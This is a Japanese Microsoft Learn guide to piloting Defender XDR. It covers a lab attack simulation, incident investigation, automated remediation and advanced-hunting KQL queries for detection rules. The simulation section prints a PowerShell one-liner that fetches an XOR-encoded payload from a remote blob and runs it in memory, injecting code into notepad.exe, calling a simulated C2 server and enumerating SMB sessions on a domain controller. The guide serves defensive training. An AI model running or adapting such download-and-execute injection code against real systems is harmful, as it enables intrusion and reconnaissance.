    - バージョン 1903 以降Windows 10実行します。
    - AD DS ドメイン コントローラー ドメインに参加しています。
    - [Microsoft Defenderウイルス対策が](https://learn.microsoft.com/ja-jp/windows/security/threat-protection/windows-defender-antivirus/configure-windows-defender-antivirus-features)有効になっています。 Microsoft Defenderウイルス対策の有効化で問題が発生した場合[は、「Microsoft Defenderウイルス対策がポリシーによって無効にされていないことを確認](https://learn.microsoft.com/ja-jp/windows/security/threat-protection/microsoft-defender-atp/troubleshoot-onboarding#ensure-that-microsoft-defender-antivirus-is-not-disabled-by-a-policy)する」を参照してください。
    - [Microsoft Defender for Endpointにオンボードされます](https://learn.microsoft.com/ja-jp/windows/security/threat-protection/microsoft-defender-atp/configure-endpoints)。

テナントとデバイス グループを使用する場合は、テスト デバイス用の専用デバイス グループを作成し、最上位にプッシュします。

もう 1 つの方法として、MICROSOFT Azure インフラストラクチャ サービスで AD DS ドメイン コントローラーとテスト デバイスを仮想マシンとしてホストします。 [シミュレートされたエンタープライズ テスト ラボ ガイドのフェーズ 1 の手順を](https://learn.microsoft.com/ja-jp/microsoft-365/enterprise/simulated-ent-base-configuration-microsoft-365-enterprise#phase-1-create-a-simulated-intranet)使用できますが、APP1 仮想マシンの作成はスキップします。

以下の図は完成したパイロット環境を示しています。

[Image: シミュレートされたエンタープライズテストラボガイドを使用した評価環境の図。]

ステルス技術を使って発見から身を隠す高度な攻撃をシミュレートします。 この攻撃はドメインコントローラー上のオープンなサーバーメッセージブロック(SMB)セッションをリストアップします。 また、ユーザーのデバイスの最近のIPアドレスも取得します。 このようなファイルレスのメモリ内攻撃は、被害者のデバイスにファイルを落とすことはありません。 代わりに、メモリ上でのみ動作します。 組み込みのシステムや管理ツールを使って環境寄生型の攻撃を行います。 また、システムプロセスにコードを注入して何をしているかを隠しています。 この挙動により、彼らは検出を回避し、デバイス上で存続できるようになります。

このシミュレーションでは、シナリオはPowerShellスクリプトから始まります。 現実の世界では、ユーザーがスクリプトを実行するように騙されることがあります。 また、このスクリプトは以前に感染したデバイスから別のコンピュータへのリモート接続から実行される場合もあります。 この挙動は攻撃者がネットワーク内で横方向に移動しようとしていることを示唆しています。 これらのスクリプトは、管理者がルーチンタスクのためにリモートでスクリプトを実行するため、検出が難しいです。

[Image: Fileless PowerShell攻撃のスクリーンショットで、プロセスインジェクションとSMB偵察攻撃が使われています。]

シミュレーション中に、攻撃によってシェルコードが一見無実のプロセスに挿入されます。 このシナリオでは、notepad.exe を使用する必要があります。 このプロセスをシミュレーション用に選択しましたが、攻撃者は実行時間の長いシステム プロセス (svchost.exe など) をターゲットにする可能性が高くなります。 その後、シェルコードは攻撃者のコマンド アンド コントロール (C2) サーバーに問い合わせて、続行方法の指示を受け取ります。 スクリプトは、ドメイン コントローラー (DC) に対して偵察クエリの実行を試みます。 偵察により、攻撃者は最近のユーザー ログイン情報に関する情報を取得できます。 攻撃者がこの情報を取得したら、ネットワーク内を横方向に移動して、特定の機密性の高いアカウントに移動できます。

重要

最適な結果を得るには、できるだけ攻撃シミュレーションの指示に従ってください。

#### 分離された AD DS ドメイン コントローラー攻撃シミュレーションを実行する

攻撃シナリオシミュレーションを実行するには:

1. パイロット環境に、分離された AD DS ドメイン コントローラーと Windows デバイスが含まれていることを確認します。
2. テスト ユーザー アカウントを使用してテスト デバイスにサインインします。
3. テスト デバイスでWindows PowerShell ウィンドウを開きます。
4. 次のシミュレーション スクリプトをコピーします。

    ```powershell
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    ;$xor = [System.Text.Encoding]::UTF8.GetBytes('WinATP-Intro-Injection');
    $base64String = (Invoke-WebRequest -URI "https://wcdstaticfilesprdeus.blob.core.windows.net/wcdstaticfiles/MTP_Fileless_Recon.txt" -UseBasicParsing).Content;Try{ $contentBytes = [System.Convert]::FromBase64String($base64String) } Catch { $contentBytes = [System.Convert]::FromBase64String($base64String.Substring(3)) };$i = 0;
    $decryptedBytes = @();$contentBytes.foreach{ $decryptedBytes += $_ -bxor $xor[$i];
    $i++; if ($i -eq $xor.Length) {$i = 0} };Invoke-Expression ([System.Text.Encoding]::UTF8.GetString($decryptedBytes))
    ```

    注:

    Web ブラウザーでこの記事を開くと、特定の文字を失ったり改行を追加したりせずにフルテキストをコピーする際に問題が発生する可能性があります。 この場合は、このドキュメントをダウンロードし、Adobe Reader で開きます。
5. コピーしたスクリプトを PowerShell ウィンドウに貼り付けて実行します。

注:

リモート デスクトップ プロトコル (RDP) を使用して PowerShell を実行している場合は、 **CTRL-V** ホットキーまたは右クリック貼り付け方法が機能しない可能性があるため、RDP クライアントで [クリップボードテキストの入力] コマンドを使用します。 PowerShell の最近のバージョンでは、そのメソッドも受け入れられない場合があります。最初にメモリ内のメモ帳にコピーし、仮想マシンでコピーしてから PowerShell に貼り付ける必要があります。

数秒後、メモ帳アプリが開きます。 シミュレートされた攻撃コードがメモ帳に挿入されます。 完全なシナリオを体験するには、自動的に生成されたメモ帳インスタンスを開いたままにします。

シミュレートされた攻撃コードは、外部 IP アドレスへの通信 (C2 サーバーのシミュレート) を試み、SMB を介してドメイン コントローラーに対する偵察を試みます。

以下のコンソール出力は、ドメインコントローラーに対するシミュレーション偵察アクションが成功裏に完了したことを示しています。

```console
ran NetSessionEnum against [DC Name] with return code result 0
```

自動インシデント対応機能の動作を見るには、 `notepad.exe` プロセスを開いたままにしてください。 Automated Incident and Response がメモ帳のプロセスを停止するのを確認できます。

#### シミュレートされた攻撃のインシデントを調査する

注:

このシミュレーションについて説明する前に、次のビデオを見て、インシデント管理を使用して、関連するアラートを調査プロセスの一部としてまとめる方法、ポータルで検出できる場所、およびセキュリティ運用にどのように役立つかを確認してください。

SOC アナリストの観点に切り替えると、Microsoft Defender ポータルで攻撃の調査を開始できるようになりました。

1. [Microsoft Defender ポータル](https://go.microsoft.com/fwlink/p/?linkid=2077139)を開きます。
2. ナビゲーション ウィンドウで、[インシデント] **& [アラート] &gt; [インシデント**] を選択します。
3. シミュレートされた攻撃の新しいインシデントがインシデント キューに表示されます。

    [Image: インシデントキューの例のスクリーンショット。]

##### 1 つのインシデントとして攻撃を調査する

Microsoft Defenderは分析データを関連付け、異なる製品からの関連するアラートや調査を一つのインシデントに集約します。 これにより、Microsoft Defenderはより広範な攻撃ストーリーを示し、SOCアナリストが複雑な脅威を理解し対応できるようにします。

このシミュレーション中に生成されたアラートは同じ脅威に関連付けられます。その結果、1 つのインシデントとして自動的に集計されます。

インシデントを表示するには:

1. [Microsoft Defender ポータル](https://go.microsoft.com/fwlink/p/?linkid=2077139)を開きます。
2. ナビゲーション ウィンドウで、[インシデント] **& [アラート] &gt; [インシデント**] を選択します。
3. 事件名の左側にある円を選択して最新のアイテムを選択してください。 サイド パネルには、関連するすべてのアラートなど、インシデントに関する追加情報が表示されます。 各インシデントには、含まれるアラートの属性に基づいて説明する一意の名前があります。

    ダッシュボードに表示されるアラートは、サービス リソースに基づいてフィルター処理できます: Microsoft Defender for Identity、Microsoft Defender for Cloud Apps、Microsoft Defender for Endpoint、Microsoft Defender XDR、および Microsoft Defender for Office 365。
4. [ **インシデント ページを開く]** を選択して、インシデントの詳細を取得します。

    [ **インシデント** ] ページでは、インシデントに関連するすべてのアラートと情報を確認できます。 この情報には、アラートに関連するエンティティと資産、アラートの検出ソース (Microsoft Defender for IdentityやMicrosoft Defender for Endpointなど)、およびそれらがリンクされた理由が含まれます。 インシデント アラートの一覧を確認すると、攻撃の進行状況が表示されます。 このビューでは、個々のアラートを確認して調査できます。

    右側のメニューから [ **インシデントの管理** ] を選択して、インシデントにタグを付け、自分に割り当て、コメントを追加することもできます。

##### 生成されたアラートを確認する

シミュレートされた攻撃中に生成されたアラートの一部を見てみましょう。

注:

シミュレートされた攻撃中に生成されたアラートのほんの一部について説明します。 Windows のバージョンと、テスト デバイスで実行されている Microsoft Defender 製品によっては、わずかに異なる順序でより多くのアラートが表示されることがあります。

[Image: 生成されたアラートの例のスクリーンショット。]

###### アラート: 疑わしいプロセスの挿入が観察されました (ソース: Microsoft Defender for Endpoint)

高度な攻撃者は、高度で隠密な方法を使用してメモリに保持し、検出ツールから非表示にします。 一般的な手法の 1 つは、悪意のある実行可能ファイルではなく、信頼されたシステム プロセス内から操作し、検出ツールとセキュリティ操作で悪意のあるコードを見つけにくくすることです。

SOC アナリストがこれらの高度な攻撃をキャッチできるように、Microsoft Defender for Endpointのディープ メモリ センサーは、さまざまなクロスプロセス コードインジェクション手法に対するこれまでにない可視性をクラウド サービスに提供します。 次の図は、 *notepad.exeへのコード* の挿入試行で Defender for Endpoint がどのように検出され、警告されるかを示しています。

[Image: 潜在的に悪意のあるコードの注入に関するアラートの例のスクリーンショット。]

###### アラート: コマンド ライン引数を指定せずに実行されたプロセスによって観察される予期しない動作 (ソース: Microsoft Defender for Endpoint)

Microsoft Defender for Endpoint検出は、多くの場合、攻撃手法の最も一般的な属性を対象とします。 この方法により、耐久性が確保され、攻撃者がより新しい戦術に切り替えるためのハードルが上がります。

大規模な学習アルゴリズムを使用して、organizationおよび世界中の一般的なプロセスの正常な動作を確立し、これらのプロセスが異常な動作を示すタイミングを監視します。 これらの異常な動作は、多くの場合、不要なコードが導入され、それ以外の場合は信頼できるプロセスで実行されていることを示します。

このシナリオでは、 *notepad.exe* プロセスは、外部の場所との通信を伴う異常な動作を示しています。 この異常な外部通信の検出は、悪意のあるコードを導入・実行する特定の方法とは独立しています。

注:

このアラートは、追加のバックエンド処理を必要とする機械学習モデルに基づいているため、このアラートがポータルに表示されるまでに時間がかかる場合があります。

アラートの詳細には、外部 IP アドレス (ピボットとして使用して調査を拡大できるインジケーター) が含まれています。

アラート プロセス ツリーで IP アドレスを選択して、IP アドレスの詳細ページを表示します。

[Image: コマンドライン引数なしで実行されたプロセスによる予期しない動作の例のスクリーンショット。]

アラート プロセス ツリーで IP アドレスを選択すると、IP アドレスの詳細ページが開き、アドレスに関する追加情報が表示されます。

[Image: IPアドレス詳細ページの例のスクリーンショット。]

###### アラート: ユーザーと IP アドレス偵察 (SMB) (ソース: Microsoft Defender for Identity)

サーバーメッセージブロック(SMB)プロトコルを用いた列挙により、攻撃者は最新のユーザーのサインイン情報を入手し、ネットワーク上で特定の機密アカウントにアクセスするための横移動を助けます。

この検出では、SMB セッション列挙がドメイン コントローラーに対して実行されたときにアラートがトリガーされます。

[Image: ユーザーおよび IP アドレスの偵察に関する Microsoft Defender for Identity アラートのサンプルのスクリーンショット。]

##### Microsoft Defender for Endpointを使用してデバイスのタイムラインを確認する

このインシデントのさまざまなアラートを調べ終わったら、Microsoft Defender ポータルでインシデント**のメイン インシデント** ページに戻ります。 [インシデント] ページの [**デバイス**] タブを選択して、Microsoft Defender for EndpointおよびMicrosoft Defender for Identityによって報告された、このインシデントに関連するデバイスを確認します。

攻撃が行われたデバイスの名前を選択して、その特定のデバイスのエンティティ ページを開きます。 そのページでは、トリガーされたアラートと関連イベントを確認できます。

[**タイムライン**] タブを選択してデバイスのタイムラインを開くと、デバイスで観察されたすべてのイベントと動作が、生成されたアラートとともに時系列で表示されます。

[Image: 挙動を含むデバイス タイムラインの例を示すスクリーンショット。]

より興味深い動作の一部を拡張すると、プロセス ツリーなどの便利な詳細が提供されます。

たとえば、アラート イベント**疑わしいプロセス インジェクションが確認されました**が見つかるまで下にスクロールします。 その下 notepad.exe  **プロセス イベントに挿入されたpowershell.exe** を選択して、サイド ウィンドウの **[イベント エンティティ** ] グラフの下に、この動作の完全なプロセス ツリーを表示します。 必要に応じて、検索バーを使用してフィルター処理を行います。

[Image: 選択したPowerShellファイル作成動作のプロセスツリーの例のスクリーンショット。]

##### Microsoft Defender for Cloud Appsを使用してユーザー情報を確認する

インシデント ページで、[ **ユーザー** ] タブを選択して、攻撃に関与したユーザーの一覧を表示します。 テーブルには、各ユーザーの **調査優先度** スコアなど、各ユーザーに関する追加情報が含まれています。

ユーザー名を選択して、詳細な調査を行うことができるユーザーのプロファイル ページを開きます。 詳細については、「[Defender for Cloud Appsの危険なユーザーを調査](https://learn.microsoft.com/ja-jp/cloud-app-security/tutorial-ueba#identify)する」を参照してください。

[Image: Defender for Cloud Apps ユーザーページのサンプルスクリーンショット。]

##### 調査と修復の自動化

注:

このシミュレーションについて説明する前に、次のビデオを見て、自動自己修復とは何か、ポータルでどこで見つけるか、セキュリティ操作にどのように役立つかを理解してください。

Microsoft Defender ポータルでインシデントに戻ってください。 [**インシデント**] ページの [**調査**] タブには、Microsoft Defender for IdentityとMicrosoft Defender for Endpointによってトリガーされた自動調査が表示されます。 以下のスクリーンショットでは、Defender for Endpointによってトリガーされた自動調査のみが表示されます。 既定では、Defender for Endpoint は、キューで見つかった成果物を自動的に修復します。これには修復が必要です。

[Image: このインシデントに関連する自動調査の例を示したスクリーンショットです。]

調査をトリガーしたアラートを選択して、[調査の **詳細** ] ページを開きます。 次の詳細が表示されます。

- 自動調査をトリガーしたアラート。
- 影響を受けたユーザーとデバイス。 他のデバイスでインジケーターが見つかった場合は、これらの他のデバイスも一覧表示されます。
- 証拠の一覧。 ファイル、プロセス、サービス、ドライバー、ネットワーク アドレスなど、検出および分析されたエンティティ。 これらのエンティティは、アラートとの関係の可能性について分析され、無害または悪意があると評価されます。
- 脅威が見つかりました。 調査中に検出された既知の脅威。

注:

タイミングによっては、自動調査がまだ実行されている可能性があります。 証拠を収集して分析し、結果を確認する前に、プロセスが完了するまで数分待ちます。 最新の結果を取得するには、[ **調査の詳細** ] ページを更新します。

[Image: 調査詳細ページの例のスクリーンショット。]

自動調査中に、Microsoft Defender for Endpointは、修復を必要とする成果物の 1 つとして挿入された notepad.exe プロセスを特定しました。 Defender for Endpoint は、自動修復の一部として疑わしいプロセスの挿入を自動的に停止します。

テスト デバイス *notepad.exe* 実行中のプロセスの一覧から消えるのを確認できます。

##### インシデントを解決する

調査が完了し、修復が確認されたら、インシデントを解決します。

[ **インシデント** ] ページで、[ **インシデントの管理**] を選択します。 状態を **[インシデントの解決** ] に設定し、分類の **場合は True アラート** を選択し、判定の **セキュリティ テスト** を選択します。

[Image: インシデント解決のためにスイッチを選択できる「インシデント管理」パネルが開いているインシデントページのスクリーンショット。]

インシデントが解決されると、Microsoft Defender ポータルと関連ポータルで関連付けられているすべてのアラートが解決されます。

これにより、インシデント分析、自動調査、インシデント解決のための攻撃シミュレーションがまとめられます。

### 手順 3. インシデントの優先度を設定する

 &gt; のクイック起動にある [Incidents & alerts  Incidents](https://go.microsoft.com/fwlink/p/?linkid=2077139) から、インシデント キューにアクセスできます。 次に例を示します。

 Microsoft Defender ポータルの [インシデント & アラート] セクションのスクリーンショット。

**「最新のインシデントおよびアラート」**セクションには、過去24時間のアラートとインシデントのグラフが表示されます。

インシデントを見直し優先順位付けするために、以下の方法があります:

- 各インシデントまたはその影響を受けるエンティティの詳細を表示するには、**Choose columns** を選択します。 これらの情報をもとに、どのインシデントを最初に分析するかを判断しましょう。
- 特定の脅威やシナリオに焦点を当てるためにフィルターを適用しましょう。 フィルターは迅速な対応が必要なインシデントを特定するのに役立ちます。

インシデント キューから **[フィルター]** を選択して **[フィルター]** ペインを開きます。 それを使って特定のインシデントのセットに絞り込む。 次に例を示します。

 Microsoft Defender ポータルの [インシデント & アラート] セクションの [フィルター] ウィンドウのスクリーンショット。

詳細については、「インシデントの [優先順位付け](https://learn.microsoft.com/ja-jp/defender-xdr/incident-queue)」を参照してください。

### 手順 4. インシデントを管理する

インシデントを管理するには、インシデント用の[**インシデントの管理**] ウィンドウから行います。 次に例を示します。

[Image: Microsoft Defender ポータルのインシデントとアラートセクションの「インシデント管理」ウィンドウのスクリーンショット。アラートセクション。]

このウィンドウは、次の場所にある [ **インシデントの管理** ] リンクから表示できます。

- インシデント キュー内のインシデントの [プロパティ] ウィンドウ。
- 事件の**概要**ページ。

インシデントを管理する方法を次に示します。

- インシデント名を編集する

    セキュリティ チームのベスト プラクティスに基づいて、自動的に割り当てられた名前を変更します。
- インシデント タグを追加する

    セキュリティ チームがインシデントを分類するために使用するタグを追加します。これは後でフィルター処理できます。
- インシデントを割り当てる

    後でフィルター処理できるユーザー アカウント名に割り当てます。
- インシデントを解決する

    修復後にインシデントを閉じます。
- その分類と決定を設定する

    インシデントを解決するときに脅威の種類を分類して選択します。
- コメントを追加する

    コメントを使って進捗を追跡したり、メモを追加したり、その他の詳細を共有したりしましょう。 インシデント詳細ページの「 **コメントと履歴** 」オプションから、コメント履歴の全記録を見ることができます。

詳細については、「インシデントの [管理](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incidents)」を参照してください。

### 手順 5. アクション センターで自動調査と対応を調べる

組織の設定により、修復アクションは自動的に実行されるか、セキュリティチームの承認を待つ必要があります。 [アクションセンター](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-action-center)には、保留中・完了済みのすべてのアクションが一か所にまとめられています。 デバイス、メールやコラボレーションのコンテンツ、アイデンティティをカバーしています。

次に例を示します。

[Image: Microsoft Defender ポータル内の Unified Action センターのスクリーンショット。]

アクションセンターから「保留中のアクション」を選択します。 その後、フライアウト ペインで承認または拒否します。 次に例を示します。

[Image: Microsoft Defender ポータルで、アクションを承認または拒否するオプションが表示されているペインのスクリーンショット。]

保留中の行動はできるだけ早く承認または拒否してください。 これにより、自動調査が期限内に完了します。

詳細については、「[自動調査と対応」および](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-autoir)[「アクション センター](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-action-center)」を参照してください。

### 手順 6. 高度なハンティング機能を使用する

注:

高度なハンティング シミュレーションについて説明する前に、次のビデオを見て、高度なハンティングの概念を理解し、ポータルで見つけることができる場所を確認し、セキュリティ運用にどのように役立つかを確認してください。

[オプションのファイルレスPowerShell攻撃シミュレーション](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond#simulate-an-attack-with-an-isolated-domain-controller-and-client-device-optional)が実際の攻撃で認証情報アクセス段階に達した場合、調査のどの段階でも高度なハンティングを利用できます。 高度なハンティングは、アラートや影響を受けたエンティティから既に知っている情報を使ってネットワーク内のイベントや記録を検索できます。

例えば、 [ユーザーおよびIPアドレス偵察(SMB)](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond#alert-user-and-ip-address-reconnaissance-smb-source-microsoft-defender-for-identity) アラートの情報を使い、 `IdentityDirectoryEvents` テーブルからSMBセッション列挙イベントを照会します。 また、 `IdentityQueryEvents` テーブルをクエリすることで他のプロトコルでのディスカバリー活動も見つけることができます。

#### ハンティング環境の要件

このシミュレーションには、1 つの内部メールボックスとデバイスが必要です。 テスト メッセージを送信するには、外部メール アカウントも必要です。

1. テナントが[Microsoft Defenderを有効にし](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-enable#confirm-that-the-service-is-on)ているか確認してください。
2. 電子メールの受信に使用するターゲット メールボックスを特定します。

    - このメールボックスは、Office 365のMicrosoft Defenderで監視する必要があります
    - 要件 3 のデバイスは、このメールボックスにアクセスする必要があります
3. テスト デバイスを構成する:

    a. バージョン 1903 以降Windows 10使用していることを確認します。

    b. テスト デバイスをテスト ドメインに参加させます。

    c. [Microsoft Defender Antivirus を有効にする](https://learn.microsoft.com/ja-jp/windows/security/threat-protection/windows-defender-antivirus/configure-windows-defender-antivirus-features)。 Microsoft Defenderウイルス対策の有効化で問題が発生した場合[は、「Microsoft Defenderウイルス対策がポリシーによって無効にされていないことを確認](https://learn.microsoft.com/ja-jp/windows/security/threat-protection/microsoft-defender-atp/troubleshoot-onboarding#ensure-that-microsoft-defender-antivirus-is-not-disabled-by-a-policy)する」を参照してください。

    d. [Microsoft Defender for Endpointへのオンボード](https://learn.microsoft.com/ja-jp/windows/security/threat-protection/microsoft-defender-atp/configure-endpoints)。

#### シミュレーションを実行する

1. 外部メール アカウントから、ハンティング環境の要件セクションの手順 2 で特定されたメールボックスに電子メールを送信します。 既存のメール フィルター ポリシーで許可される添付ファイルを含めます。 このファイルは、悪意のあるファイルや実行可能ファイルである必要はありません。 推奨されるファイルの種類は*、.pdf*、 *.exe* (許可されている場合)、または office ドキュメントの種類 (Word ファイルなど) です。
2. ハンティング環境要件セクションの手順 3 で定義されているように構成されたデバイスから送信された電子メールを開きます。 添付ファイルを開くか、デバイスにファイルを保存します。

##### 狩りに行く

1. [Microsoft Defender ポータル](https://go.microsoft.com/fwlink/p/?linkid=2077139)を開きます。
2. ナビゲーション ウィンドウで、[ハンティング] **&gt; [高度なハンティング**] を選択します。
3. メール イベントを収集することから始まるクエリを作成します。

    1. [ **クエリ] &gt; [新規] を選択します**。
    2. [**高度なハンティング**] の**下の [Email** グループ] で、[**EmailEvents**] をダブルクリックします。 これはクエリ ウィンドウに表示されます。

        ```console
        EmailEvents
        ```
    3. クエリの時間枠を過去 24 時間に変更します。 上記のシミュレーションを実行したときに送信した電子メールが過去 24 時間であると仮定した場合は、必要に応じて時間枠を変更します。
    4. **[クエリの実行]** を選択します。 パイロット環境によって結果が異なる場合があります。

        注:

        次のステップで示すように、結果を絞り込む **ためのwhere** 条件を追加できます。

        [Image: Microsoft Defender ポータル内の Advanced Hunting ページのスクリーンショット。]

        注:

        高度なハンティングでは、クエリ結果が表形式データとして表示されます。 グラフなどの他の形式のデータを表示することもできます。
    5. 結果を確認し、開いたメールを特定できるかどうかを確認します。 高度なハンティングでメッセージが表示されるまでに最大 2 時間かかる場合があります。 結果を絞り込むには、クエリに **where** 条件を追加して、SenderMailFromDomain として "yahoo.com" を持つメールのみを検索できます。 次に例を示します。

        ```console
        EmailEvents
        | where SenderMailFromDomain == "yahoo.com"
        ```
    6. クエリから結果の行を選択して、レコードを検査できるようにします。

        [Image: Microsoft Defender ポータルの Advanced Hunting ページの Inspect record セクションのスクリーンショット。]
4. メールが表示されることを確認したら、添付ファイルのフィルターを追加します。 環境内の添付ファイルを含むすべてのメールに焦点を当てます。 このシミュレーションでは、環境から送信されるメールではなく、受信メールに焦点を当てます。 メッセージを特定するために追加したフィルターをすべて削除し、"| where **AttachmentCount &gt; 0** and **EmailDirection** == **"Inbound""** を追加します。

    以下のクエリは添付ファイル付きの受信メールのみを返すため、最初のクエリからの結果が絞られます。

    ```console
    EmailEvents
    | where AttachmentCount > 0 and EmailDirection == "Inbound"
    ```
5. 次に、結果セットへの添付ファイル (ファイル名、ハッシュなど) に関する情報を含めます。 これを行うには、 **EmailAttachmentInfo** テーブルを結合します。 結合に使用する一般的なフィールド (この場合は **NetworkMessageId** と **RecipientObjectId) です**。

    以下のクエリは、 **EmailAttachmentInfo** テーブルに加入して、ファイル名やハッシュなどの添付ファイルの詳細を結果に追加することで、前回のクエリを発展させています。 また、タイムスタンプフィールドの名前を **EmailTimestamp** に変更することで、後のステップでメールのタイムスタンプとファイルアクションのタイムスタンプを区別できるようになっています。

    ```console
    EmailEvents
    | where AttachmentCount > 0 and EmailDirection == "Inbound"
    | project-rename EmailTimestamp=Timestamp
    | join EmailAttachmentInfo on NetworkMessageId, RecipientObjectId
    ```
6. 次に、**EmailAttachmentInfo** テーブルの **SHA256** 値を使用して、そのハッシュの **DeviceFileEvents** (エンドポイントで発生したファイル アクション) を検索します。 ここでの共通フィールドは、添付ファイルの SHA256 ハッシュです。

    以下のクエリは、前のクエリを拡張し、**SHA256**ハッシュを使って**DeviceFileEvents**テーブルを結合します。 これにより、メール添付ファイルとエンドポイント上のファイル操作を関連付け、どのデバイスがファイルを受け取ったのか、何が起こったのかを確認できます。 結果には、デバイス名、アクションの種類（FileCreated イベントに絞り込まれたもの）、ファイルの保存場所、プロセスに関連付けられたアカウント名など、Microsoft Defender for Endpoint のエンドポイントの詳細が含まれます。

    ```console
    EmailEvents
    | where AttachmentCount > 0 and EmailDirection == "Inbound"
    | project-rename EmailTimestamp=Timestamp
    | join EmailAttachmentInfo on NetworkMessageId, RecipientObjectId
    | join DeviceFileEvents on SHA256
    | where ActionType == "FileCreated"
    ```

    これで、ユーザーが添付ファイルを開いたり保存したりしたすべての受信メールを識別するクエリが作成されました。 このクエリを絞り込んで、特定の送信者ドメイン、ファイル サイズ、ファイルの種類などをフィルター処理することもできます。
7. 関数は特別な種類の結合であり、その普及率、署名者、発行者情報などのファイルに関するより多くの TI データをプルできます。ファイルの詳細を取得するには、 **FileProfile()** 関数エンリッチメントを使用します。

    ```console
    EmailEvents
    | where AttachmentCount > 0 and EmailDirection == "Inbound"
    | project-rename EmailTimestamp=Timestamp
    | join EmailAttachmentInfo on NetworkMessageId, RecipientObjectId
    | join DeviceFileEvents on SHA256
    | where ActionType == "FileCreated"
    | distinct SHA1
    | invoke FileProfile()
    ```

##### 検出を作成

将来発生した場合に **アラートを受け取** る情報を識別するクエリを作成したら、クエリからカスタム検出を作成できます。

カスタム検出では、設定した頻度に応じてクエリが実行され、クエリの結果によって、選択した影響を受ける資産に基づいてセキュリティ アラートが作成されます。 これらのアラートはインシデントに関連付けられます。また、いずれかの製品によって生成されるその他のセキュリティ アラートとしてトリアージできます。

1. クエリ ページで、前の手順で追加した `distinct SHA1` 行と `invoke FileProfile()` 行を削除し、[ **検出ルールの作成**] を選択します。

    [Image: Microsoft Defender ポータルの Advanced Hunting ページのクエリ編集セクションのスクリーンショット。]

    注:

    [ **検出ルールの作成** ] を選択し、クエリに構文エラーがある場合、検出ルールは保存されません。 クエリをダブルチェックして、エラーがないことを確認します。
2. 必要なフィールドに、セキュリティ チームがアラート、生成された理由、実行する必要があるアクションを理解できるようにする情報を入力します。

    [Image: Microsoft Defender ポータルのアラートの詳細ページのスクリーンショット。]

    次のユーザーがこの検出ルールアラートについて情報に基づいた判断を下せるように、フィールドを明確に記入してください。
3. このアラートで影響を受けたエンティティを選択します。 この場合は、[デバイスと**メールボックス**] を選択**します**。

    [Image: Microsoft Defender ポータル内の影響を受けたエンティティ詳細ページのスクリーンショット。]
4. アラートがトリガーされた場合に実行するアクションを決定します。 この検出ルールではアンチウイルススキャンを実行してください。ただし、他の対策も可能です。

    [Image: Microsoft Defender ポータルのアクションページのスクリーンショット。]
5. アラート ルールのスコープを選択します。 このクエリにはデバイスが含まれるため、デバイス グループは、Microsoft Defender for Endpointコンテキストに従ってこのカスタム検出に関連します。 影響を受けるエンティティとしてデバイスを含まないカスタム検出を作成する場合、スコープは適用されません。

    [Image: Microsoft Defender ポータル内のスコープページのスクリーンショット。]

    今回のMicrosoft Defender XDRパイロット展開では、このルールを本番環境のテスト機器の一部に限定したほうがよいでしょう。
6. **[作成]** を選択します。 次に、ナビゲーションパネルから「 **調査と対応**&gt;**検出**&gt;**カスタム検出ルール** 」を選択します。

    [Image: Microsoft Defender ポータルのカスタム検出ルールオプションのスクリーンショット。]

    [Image: Microsoft Defender ポータル内の検出ルールと実行詳細を表示するページのスクリーンショット。]

    このページから検出ルールを選択すると、詳細ページが開きます。

    [Image: Microsoft Defender ポータルでトリガーされたアラートの詳細を表示するページのスクリーンショット。]

#### 高度な狩猟に関する専門家のトレーニング

**『Tracking the adversary』**は、新米のセキュリティアナリストや経験豊富な脅威ハンター向けのウェブキャストシリーズです。 高度なハンティングの基本から、独自の高度なクエリを作成するところまで順を追って説明します。

開始するには、「 [高度なハンティングに関するエキスパート トレーニング](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-expert-training) を受ける」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/pilot-deploy-overview"} -->
## Microsoft Defenderをどのようにパイロット化し、展開すればいいですか? - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview
- Summary: Microsoft Defenderおよびそのコンポーネントを本番のMicrosoft 365テナントでパイロットおよび展開する方法。

**適用対象:**

- Microsoft Defender XDR

この一連の記事では、本番テナントでMicrosoft Defenderのコンポーネントをパイロット運用し、その機能や能力を評価し、組織全体での展開を完成させるまでの全プロセスをステップアップします。

eXtended の検出と応答 (XDR) ソリューションは、かつて分離されたシステムから脅威データを受け取り、それらを統合してパターンを確認し、疑わしいサイバー攻撃に迅速に対処できるため、サイバー セキュリティの一歩前進です。

Microsoft Defender XDR:

- ID、エンドポイント、電子メール、クラウド アプリのサイバー攻撃に関する情報を 1 か所で組み合わせた XDR ソリューションです。 人工知能 (AI) と自動化を利用して、一部の種類の攻撃を自動的に停止し、影響を受ける資産を安全な状態に修復します。
- クラウドベースの統合された侵害前および侵害後のエンタープライズ防御スイートです。 ID、エンドポイント、電子メール、クラウド アプリ、およびデータ全体の防止、検出、調査、応答を調整します。
- 脅威の保護と検出を提供することで、強力なゼロ トラスト アーキテクチャに貢献します。 これは、侵害によるビジネス上の損害を防止または軽減するのに役立ちます。 詳細については、「Microsoft ゼロ トラスト導入フレームワークで[脅威保護と XDR](https://learn.microsoft.com/ja-jp/security/zero-trust/adopt/prevent-reduce-business-damage-breach-threat-protection) ビジネス シナリオを実装する」を参照してください。

### Microsoft Defenderのコンポーネントとアーキテクチャ

この表はMicrosoft Defenderの構成要素を示しています。

| コンポーネント | 説明 | 詳細情報 |
| --- | --- | --- |
| Microsoft Defender for Identity | オンプレミスの Active Directory Domain Services (AD DS) と Active Directory フェデレーション サービス (AD FS) (AD FS) からのシグナルを使用して、組織を標的とした高度な脅威、侵害された ID、および悪意のある内部関係者によるアクションを特定、検出、調査します。 | [Microsoft Defender for Identity とは?](https://learn.microsoft.com/ja-jp/defender-for-identity/what-is) |
| すべてのクラウド メールボックスの組み込みのセキュリティ機能 | スパムやマルウェアからorganizationを保護するのに役立つネイティブのクラウドベースの SMTP リレーおよびフィルタリング サービス。 | [すべてのクラウド メールボックスの組み込みのセキュリティ機能](https://learn.microsoft.com/ja-jp/defender-office-365/eop-about) |
